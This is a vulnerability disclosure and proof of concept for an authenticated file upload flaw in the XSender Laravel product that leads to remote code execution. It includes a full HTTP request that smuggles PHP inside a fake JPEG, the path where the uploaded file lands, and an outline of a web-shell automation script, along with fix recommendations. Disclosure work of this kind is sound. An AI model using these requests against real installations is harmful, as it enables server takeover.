# 📂 XSender - Arbitrary File Upload via Support Ticket Attachment

📌 **Product Information**  
**Platform**: Laravel  
**Affected Feature**: Support Ticket File Attachment  
**Tested Vulnerability**: Unrestricted File Upload (PHP Code Execution)  
**CVE**: Not Assigned  
**Severity**: Critical (Authenticated File Upload to RCE)  
**CWE ID**: CWE-434  
**CWE Name**: Unrestricted Upload of File with Dangerous Type  
**Patched**: ❌ Not Applicable  
**Patch Priority**: 🔴 High  
**Date Published**: August 11, 2025  
**Researcher**: Yucaerin  
**Vendor**: [iGenSolutions Ltd](https://codecanyon.net/user/igensolutionsltd)  
**Product**: [XSender - Mass Email and SMS Messaging for Digital Marketing](https://codecanyon.net/item/xsender-mass-email-and-sms-messaging-for-digital-marketing/39055616)

**Vulnerable Endpoint**:
- `POST /user/support/tickets/reply/{ticket_id}`

---

⚠️ **Summary of the Vulnerability**  
The support ticket reply feature allows authenticated users to attach files without proper validation. This lack of server-side checks on file type and content enables attackers to upload arbitrary PHP files disguised as images.  
Once uploaded, the file is stored in a web-accessible directory (`/assets/file/ticket/`), where it can be accessed and executed, leading to **Remote Code Execution (RCE)**.

---

## 🧪 Proof of Concept (PoC)  

### ➤ Step 1 - Upload PHP File via Ticket Reply
Example request:
```http
POST /user/support/tickets/reply/5 HTTP/1.1
Host: localhost
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="_token"

pATMY0LqcjDuu5qcJpvcAxeOphOSlrtw1wkviGU8
------WebKitFormBoundary
Content-Disposition: form-data; name="message"

asfasf
------WebKitFormBoundary
Content-Disposition: form-data; name="file[]"; filename="bq.php"
Content-Type: image/jpeg

ÿØÿà<?php echo 'HELLO WOLLY'; ?>
------WebKitFormBoundary--
```

**Server Response:**
```
HTTP/1.1 302 Found
Location: /user/support/tickets/reply/5
```

---

### ➤ Step 2 - Locate Uploaded File
1. Navigate to the ticket details page:  
   ```
   /user/support/ticket/details/1
   ```
2. Download the attached file from the ticket.  
   The file will be stored under:
   ```
   /assets/file/ticket/{uploaded_filename}.php
   ```

---

### ➤ Step 3 - Execute Payload
Access the uploaded PHP file directly:
```
http://localhost/assets/file/ticket/{uploaded_filename}.php
```
**Output:**
```
HELLO WOLLY
```

✅ **Indicators of Success**:
- PHP file executes server-side code.
- Arbitrary code execution possible.

---

## 🔍 Where’s the Flaw?
- No restriction on allowed file extensions or MIME types.
- No scanning of file content for dangerous code.
- Upload directory executes `.php` files.

---

## 🔐 Recommendation
- Restrict uploads to safe file types (e.g., `.jpg`, `.png`, `.pdf`) server-side.
- Verify file MIME type and inspect file headers (magic bytes).
- Store uploads outside the web root and serve them via secure download scripts.
- Configure web server to prevent execution of scripts in upload directories.
- Sanitize file names and enforce strict storage paths.

---

## ⚙️ Optional Automation Features
An exploit script could:
- Authenticate with valid user credentials.
- Upload a PHP web shell disguised as an image.
- Retrieve file path from ticket details.
- Access the file directly to gain RCE.

---

## ⚠️ Disclaimer  
This PoC is for **educational and authorized security testing** only.  
Do **not** target systems without explicit permission. Unauthorized exploitation is illegal.
